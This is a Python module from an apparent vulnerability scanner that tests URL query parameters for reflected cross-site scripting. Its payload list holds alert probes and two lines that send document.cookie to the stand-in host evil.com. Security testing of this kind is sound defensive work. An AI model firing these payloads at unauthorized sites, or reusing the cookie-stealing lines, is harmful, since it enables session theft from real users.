"""XSS Check - test URL parameters for reflected cross-site scripting."""

from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import requests
from scanner.models import Finding, create_session


def run(url, session, verbose=False):
    """Test URL query parameters for reflected XSS vulnerabilities."""
    findings = []

    payloads = [
        '<script>alert(1)</script>',
        '<img src=x onerror=alert(1)>',
        '"><script>alert(1)</script>',
        '<ScRiPt>alert(1)</ScRiPt>',
        '<svg onload=alert(1)>',
        '" onfocus="alert(1)" autofocus="',
        "'-alert(1)-'",
        '<script>fetch("https://evil.com/?c="+document.cookie)</script>',
        '<img src=x onerror=fetch("https://evil.com/?c="+document.cookie)>',
    ]

    parsed = urlparse(url)
    params = parse_qs(parsed.query)

    for param in params:
        for payload in payloads:
            try:
                test_params = params.copy()
                test_params[param] = [payload]
                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse(parsed._replace(query=new_query))
                r = session.get(test_url, timeout=15)
                if payload in r.text or payload.lower() in r.text:
                    findings.append(Finding(
                        'HIGH',
                        f'Possible XSS in parameter "{param}"',
                        f'The parameter "{param}" reflects the XSS payload in the response, '
                        f'indicating a potential reflected cross-site scripting vulnerability.',
                        f'Payload: {payload}\nURL: {test_url}',
                        'Use context-appropriate output encoding. Implement Content-Security-Policy header.'
                    ))
                    break
            except requests.RequestException:
                continue

    # Check for form-based XSS (inputs that echo back)
    try:
        r = session.get(url, timeout=15)
        from urllib.parse import urljoin
        text = r.text.lower()
        # Quick check: if the page has forms with GET method, test their inputs
        if '<form' in text and 'action' in text:
            findings.append(Finding(
                'INFO',
                'Forms detected for XSS review',
                'The page contains forms. Manual testing is recommended to check for stored XSS.',
                'URL: ' + url,
                'Manually test all form inputs for XSS. Ensure output encoding and CSP are configured.'
            ))
    except requests.RequestException:
        pass

    return findings


def check_xss(url, timeout=15):
    """Wrapper for vulnscanner.py entry point."""
    session = create_session()
    return run(url, session, verbose=False)
